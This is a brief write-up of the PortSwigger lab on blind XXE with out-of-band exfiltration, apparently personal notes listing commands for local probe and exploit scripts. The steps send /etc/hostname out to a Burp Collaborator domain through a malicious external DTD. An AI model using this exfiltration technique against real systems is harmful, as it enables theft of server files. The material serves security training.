# Exploiting blind XXE to exfiltrate data using a malicious external DTD

https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration

## Exploit

1. `python -m lib.xxe.probe <lab-url>` — the response does not echo the file, so this is blind.
2. Copy a Burp Collaborator payload (Collaborator tab → "Copy to clipboard").
3. `python -m lib.xxe.probe <lab-url> --file http://<collaborator-domain>/` then "Poll now" — a DNS/HTTP hit confirms outbound is allowed.
4. `python -m lib.xxe.oob <lab-url> <exploit-url> <collaborator-domain>`
5. "Poll now" again; read the `/etc/hostname` contents from the HTTP interaction's `?x=`.
